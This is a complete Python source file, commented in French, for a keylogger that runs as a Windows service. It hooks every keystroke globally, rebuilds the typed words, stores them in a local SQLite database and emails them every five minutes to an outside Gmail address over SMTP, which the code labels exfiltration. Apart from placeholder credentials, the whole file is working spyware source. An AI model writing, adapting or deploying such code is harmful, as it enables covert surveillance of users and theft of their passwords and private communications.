#!/usr/bin/env python3
"""
Keylogger Windows Service
- Capture clavier global (pynput)
- Exfiltration SMTP périodique
- Logging fichier absolu
- Gestion robuste des erreurs
"""

import os
import sys
import time
import sqlite3
import smtplib
import logging
import threading
import traceback
from datetime import datetime
from email.message import EmailMessage

# --- Imports Service Windows ---
import win32serviceutil
import win32service
import win32event
import servicemanager

try:
    from pynput import keyboard
except ImportError:
    # En cas de test hors service, on peut simuler l'erreur
    print("Erreur: pynput non installé. Installez-le avec: pip install pynput")
    sys.exit(1)

# ============================================================
# 1. CONFIGURATION
# ============================================================

SMTP_HOST = "smtp.gmail.com"
SMTP_PORT = 587
EMAIL = "xxxxxxxxx@gmail.com"
APP_PASSWORD = "xxxxxxxxxx"
DESTINATAIRE = "xxxxxxxxxx@gmail.com"

# Chemins Absolus (Critique pour un service)
APP_DIR = r"C:\ProgramData\TestKeylogger"
DB_PATH = os.path.join(APP_DIR, "keylog.db")
LOG_FILE = os.path.join(APP_DIR, "keylogger.log")

INTERVALLE = 300  # Secondes entre deux envois 

# Configuration Logging
logging.basicConfig(
    filename=LOG_FILE,
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(message)s',
    datefmt='%Y-%m-%d %H:%M:%S'
)
logger = logging.getLogger(__name__)

# ============================================================
# 2. LOGIQUE MÉTIER (Keylogger + SMTP)
# ============================================================

def init_db(path):
    """Initialise la base SQLite."""
    os.makedirs(os.path.dirname(path), exist_ok=True)
    conn = sqlite3.connect(path, check_same_thread=False)
    conn.execute(
        "CREATE TABLE IF NOT EXISTS words ("
        " id INTEGER PRIMARY KEY AUTOINCREMENT, "
        " word TEXT NOT NULL, "
        " timestamp REAL NOT NULL)"
    )
    conn.execute(
        "CREATE TABLE IF NOT EXISTS keys ("
        " id INTEGER PRIMARY KEY AUTOINCREMENT, "
        " key TEXT NOT NULL, "
        " timestamp REAL NOT NULL)"
    )
    conn.commit()
    return conn

def serialize_key(key):
    """Convertit une touche pynput en string."""
    if key is None:
        return "unknown"
    if isinstance(key, keyboard.Key):
        return key.name
    char = getattr(key, "char", None)
    if char is not None:
        return char
    return "unknown"

class WordProcessor:
    """Reconstruction des mots."""
    def __init__(self, on_word=None):
        self._current = []
        self._on_word = on_word

    def press(self, key):
        if key == keyboard.Key.esc:
            # Dans un service, ESC ne doit pas arrêter le service, 
            # mais on peut le logger comme touche spéciale.
            # On retourne True pour continuer l'écoute.
            pass 
        if key == keyboard.Key.backspace:
            if self._current:
                self._current.pop()
            return True
        if key in (keyboard.Key.space, keyboard.Key.enter, keyboard.Key.tab):
            self.flush()
            return True
        char = getattr(key, "char", None)
        if char is not None:
            if char.isspace() or not char.isprintable():
                self.flush()
            else:
                self._current.append(char)
        return True

    def flush(self):
        word = "".join(self._current).strip()
        if word and self._on_word is not None:
            self._on_word(word)
        self._current = []

def generer_rapport():
    """Génère le contenu du rapport email."""
    try:
        with sqlite3.connect(DB_PATH) as conn:
            cursor = conn.cursor()
            rapport = []
            cursor.execute("SELECT word, timestamp FROM words ORDER BY id ASC")
            rows_words = cursor.fetchall()
            
            if rows_words:
                mots_formates = "\n".join(
                    f"  - {word} (timestamp : {ts})" for word, ts in rows_words
                )
                rapport.append(
                    f"Table : words\n"
                    f"Nombre d'enregistrements : {len(rows_words)}\n"
                    f"Mots enregistrés :\n{mots_formates}\n"
                )
            else:
                rapport.append("Table : words\nAucun mot enregistré.\n")

            cursor.execute("SELECT COUNT(*), MAX(timestamp) FROM keys")
            total_keys, derniere_activite_keys = cursor.fetchone()
            rapport.append(
                f"Table : keys\n"
                f"Nombre d'enregistrements : {total_keys}\n"
                f"Derniere activite : {derniere_activite_keys}\n"
            )
            return "\n".join(rapport)
    except sqlite3.Error as e:
        return f"Database Error: {e}"

def envoyer_mail(numero):
    """Envoie le rapport par email avec retry logic."""
    msg = EmailMessage()
    msg["Subject"] = f"Rapport keylog.db #{numero}"
    msg["From"] = EMAIL
    msg["To"] = DESTINATAIRE

    contenu = (
        f"RAPPORT AUTOMATIQUE keylog.db #{numero}\n"
        f"{'=' * 40}\n\n"
        f"Date : {time.strftime('%Y-%m-%d %H:%M:%S')}\n\n"
        f"{generer_rapport()}"
    )
    msg.set_content(contenu)

    for attempt in range(3):
        try:
            with smtplib.SMTP(SMTP_HOST, SMTP_PORT, timeout=30) as server:
                server.ehlo()
                server.starttls()
                server.ehlo()
                server.login(EMAIL, APP_PASSWORD)
                server.send_message(msg)
            logger.info(f"Email #{numero} envoyé avec succès.")
            return True
        except smtplib.SMTPAuthenticationError:
            logger.critical("Erreur d'authentification SMTP. Vérifiez APP_PASSWORD.")
            return False
        except Exception as e:
            logger.warning(f"Échec tentative {attempt+1}/3 pour l'email: {e}")
            time.sleep(5)
    return False

def capture_loop(is_running_check):
    """
    Boucle de capture clavier.
    is_running_check: fonction qui retourne False si le service doit s'arrêter.
    """
    conn = init_db(DB_PATH)
    cur = conn.cursor()

    def record_key(key):
        try:
            cur.execute(
                "INSERT INTO keys (key, timestamp) VALUES (?, ?)",
                (serialize_key(key), time.time()),
            )
            conn.commit()
        except sqlite3.Error as e:
            logger.error(f"Erreur DB insert key: {e}")

    def on_word(word):
        try:
            cur.execute(
                "INSERT INTO words (word, timestamp) VALUES (?, ?)",
                (word, time.time()),
            )
            conn.commit()
        except sqlite3.Error as e:
            logger.error(f"Erreur DB insert word: {e}")

    proc = WordProcessor(on_word=on_word)

    def on_press(key):
        record_key(key)
        # proc.press retourne False seulement si on veut stopper le listener
        # Ici, on ignore le retour False de proc pour rester actif tant que le service tourne
        proc.press(key)
        return True

    logger.info("Démarrage du listener clavier...")
    with keyboard.Listener(on_press=on_press) as listener:
        # Attend que le service soit stoppé
        while is_running_check():
            listener.join(timeout=1)
            if not is_running_check():
                break
        
    logger.info("Arrêt du listener clavier.")
    conn.close()

def exfil_loop(is_running_check):
    """Boucle d'exfiltration email."""
    compteur = 0
    logger.info("Démarrage de la boucle d'exfiltration.")
    while is_running_check():
        # Sleep découpage pour réactivité au stop
        for _ in range(INTERVALLE * 10):
            if not is_running_check():
                break
            time.sleep(0.1)
            
        if not is_running_check():
            break
        
        compteur += 1
        try:
            envoyer_mail(compteur)
        except Exception as e:
            logger.error(f"Erreur inattendue dans exfil_loop: {e}")
            logger.debug(traceback.format_exc())

# ============================================================
# 3. CLASSE SERVICE WINDOWS
# ============================================================

class KeyloggerService(win32serviceutil.ServiceFramework):
    _svc_name_ = "keylogger"
    _svc_display_name_ = "TestKeylogger"
    _svc_description_ = "Service de capture clavier et exfiltration SMTP."

    def __init__(self, args):
        win32serviceutil.ServiceFramework.__init__(self, args)
        self.hWaitStop = win32event.CreateEvent(None, 0, 0, None)
        self.is_running = True
        self._threads = []

    def SvcStop(self):
        """Appelé quand Windows demande l'arrêt du service."""
        self.ReportServiceStatus(win32service.SERVICE_STOP_PENDING)
        logger.info("Arrêt du service demandé...")
        
        self.is_running = False
        win32event.SetEvent(self.hWaitStop)
        
        # Attendre la fin des threads
        for t in self._threads:
            if t.is_alive():
                t.join(timeout=5)
                
        logger.info("Service arrêté proprement.")

    def SvcDoRun(self):
        """Appelé quand Windows démarre le service."""
        # 1. Déclarer le service comme "RUNNING" immédiatement
        # Sinon, erreur 1053 si la logique prend trop de temps
        self.ReportServiceStatus(win32service.SERVICE_RUNNING)
        servicemanager.LogMsg(servicemanager.EVENTLOG_INFORMATION_TYPE,
                              servicemanager.PYS_SERVICE_STARTED,
                              f"{self._svc_name_} démarré.")
        
        logger.info(f"Service démarré avec le PID {os.getpid()}.")
        
        # 2. Lancer les threads métier
        # On passe une lambda qui vérifie self.is_running
        # pour que les boucles s'arrêtent proprement
        
        thread_capture = threading.Thread(
            target=capture_loop, 
            args=(lambda: self.is_running,),
            daemon=True
        )
        thread_exfil = threading.Thread(
            target=exfil_loop, 
            args=(lambda: self.is_running,),
            daemon=True
        )
        
        self._threads = [thread_capture, thread_exfil]
        
        for t in self._threads:
            t.start()

        # 3. Attendre le signal d'arrêt (hWaitStop)
        # C'est le thread principal du service qui bloque ici.
        # Quand SvcStop est appelé, l'événement est set et WaitForSingleObject retourne.
        win32event.WaitForSingleObject(self.hWaitStop, win32event.INFINITE)

# ============================================================
# 4. POINT D'ENTRÉE
# ============================================================

if __name__ == '__main__':
    # Gère les commandes install, remove, start, stop, debug
    # 'debug' lance le service en console pour le débogage
    win32serviceutil.HandleCommandLine(KeyloggerService)